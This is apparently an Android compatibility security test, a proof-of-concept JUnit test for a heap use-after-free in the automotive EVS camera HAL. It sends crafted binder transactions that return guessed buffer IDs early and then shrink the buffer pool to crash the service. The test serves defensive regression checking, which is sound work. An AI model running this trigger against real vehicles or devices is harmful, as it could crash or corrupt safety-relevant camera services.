/*
 * Copyright (C) 2026 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package android.security.cts.cve_2026_58926;

import static org.junit.Assert.assertFalse;
import static org.junit.Assume.assumeNoException;
import static org.junit.Assume.assumeNotNull;

import android.hardware.HardwareBuffer;
import android.os.Binder;
import android.os.IBinder;
import android.os.Parcel;
import android.os.RemoteException;
import androidx.test.runner.AndroidJUnit4;
import org.junit.Test;
import org.junit.runner.RunWith;

@RunWith(AndroidJUnit4.class)
public class DeviceTest {

  @Test
  public void testPoc() throws Exception {
    IBinder evsEnumerator = null;
    try {
      Object serviceManager =
          Class.forName("android.os.ServiceManager")
              .getMethod("getService", String.class)
              .invoke(null, "android.hardware.automotive.evs.IEvsEnumerator/default");
      evsEnumerator = (IBinder) serviceManager;
    } catch (Exception e) {
      assumeNoException("ServiceManager not accessible or EVS HAL not found", e);
    }
    assumeNotNull("EVS HAL service not found", evsEnumerator);

    String cameraId = null;
    Parcel data = Parcel.obtain();
    Parcel reply = Parcel.obtain();
    try {
      data.writeInterfaceToken("android.hardware.automotive.evs.IEvsEnumerator");
      evsEnumerator.transact(4, data, reply, 0); // 4: getCameraList
      reply.readException();
      int count = reply.readInt();
      if (count > 0 && reply.readInt() != 0) {
        reply.readInt(); // skip size field
        cameraId = reply.readString(); // @utf8InCpp String id;
      }
    } catch (SecurityException e) {
      assumeNoException("Permission denied interacting with EVS HAL", e);
    } finally {
      data.recycle();
      reply.recycle();
    }

    assumeNotNull("No EVS cameras found on this device", cameraId);

    IBinder camera = null;
    data = Parcel.obtain();
    reply = Parcel.obtain();
    try {
      data.writeInterfaceToken("android.hardware.automotive.evs.IEvsEnumerator");
      data.writeString(cameraId);

      // Stable AIDL parcelable Stream
      data.writeInt(1); // null flag
      int streamStart = data.dataPosition();
      data.writeInt(0); // size placeholder
      data.writeInt(0); // id
      data.writeInt(0); // streamType = OUTPUT
      data.writeInt(640); // width
      data.writeInt(360); // height
      data.writeInt(30); // framerate
      data.writeInt(1); // format = RGBA_8888
      data.writeLong(0); // usage
      data.writeInt(0); // rotation
      int streamEnd = data.dataPosition();
      data.setDataPosition(streamStart);
      data.writeInt(streamEnd - streamStart);
      data.setDataPosition(streamEnd);

      evsEnumerator.transact(10, data, reply, 0); // 10: openCamera
      reply.readException();
      camera = reply.readStrongBinder();
    } catch (SecurityException e) {
      assumeNoException("Permission denied opening EVS camera", e);
    } finally {
      data.recycle();
      reply.recycle();
    }

    assumeNotNull("Failed to open EVS camera", camera);

    data = Parcel.obtain();
    reply = Parcel.obtain();
    try {
      data.writeInterfaceToken("android.hardware.automotive.evs.IEvsCamera");
      data.writeStrongBinder(new Binder()); // Dummy callback interface
      camera.transact(16, data, reply, 0); // 16: startVideoStream
      reply.readException();
    } catch (SecurityException e) {
      assumeNoException("Permission denied starting video stream", e);
    } finally {
      data.recycle();
      reply.recycle();
    }

    boolean crashed = false;
    try (HardwareBuffer hb =
        HardwareBuffer.create(
            640, 360, HardwareBuffer.RGBA_8888, 1, HardwareBuffer.USAGE_CPU_READ_OFTEN)) {
      for (int iter = 0; iter < 100; iter++) {
        // Expand buffer pool to force allocation
        data = Parcel.obtain();
        reply = Parcel.obtain();
        data.writeInterfaceToken("android.hardware.automotive.evs.IEvsCamera");
        data.writeInt(5);
        camera.transact(15, data, reply, 0); // 15: setMaxFramesInFlight(5)
        data.recycle();
        reply.recycle();

        // Attacker guesses buffer ID and returns it preemptively to trigger `inUse = false`
        for (int id = 0; id < 5; id++) {
          data = Parcel.obtain();
          reply = Parcel.obtain();
          data.writeInterfaceToken("android.hardware.automotive.evs.IEvsCamera");

          data.writeInt(1); // array size = 1
          data.writeInt(1); // non-null BufferDesc array element

          int descStart = data.dataPosition();
          data.writeInt(0); // size placeholder
          data.writeInt(1); // non-null HardwareBuffer
          hb.writeToParcel(data, 0);
          data.writeInt(4); // pixelSizeBytes
          data.writeInt(id); // guessed bufferId
          data.writeString(""); // deviceId
          data.writeLong(0); // timestamp
          data.writeByteArray(new byte[0]); // metadata
          data.writeInt(-1); // exposureSettings array null
          data.writeInt(-1); // histograms array null
          data.writeInt(-1); // grids array null
          data.writeInt(0); // embeddedData object null

          int descEnd = data.dataPosition();
          data.setDataPosition(descStart);
          data.writeInt(descEnd - descStart);
          data.setDataPosition(descEnd);

          camera.transact(1, data, reply, 0); // 1: doneWithFrame
          data.recycle();
          reply.recycle();
        }

        // Shrink the buffer pool, freeing the falsely returned handles and triggering the Heap UAF
        data = Parcel.obtain();
        reply = Parcel.obtain();
        data.writeInterfaceToken("android.hardware.automotive.evs.IEvsCamera");
        data.writeInt(1);
        camera.transact(15, data, reply, 0); // 15: setMaxFramesInFlight(1)
        data.recycle();
        reply.recycle();

        Thread.sleep(10);

        // Ping the camera to verify if the HAL process crashed (UAF causes SIGSEGV)
        data = Parcel.obtain();
        reply = Parcel.obtain();
        data.writeInterfaceToken("android.hardware.automotive.evs.IEvsCamera");
        camera.transact(3, data, reply, 0); // 3: getCameraInfo
        data.recycle();
        reply.recycle();
      }
    } catch (SecurityException e) {
      assumeNoException("Test interrupted by SecurityException", e);
    } catch (RemoteException e) {
      crashed = true;
    }

    assertFalse(
        "EVS HAL crashed, indicating a successful Heap Use-After-Free exploit bypass", crashed);
  }
}
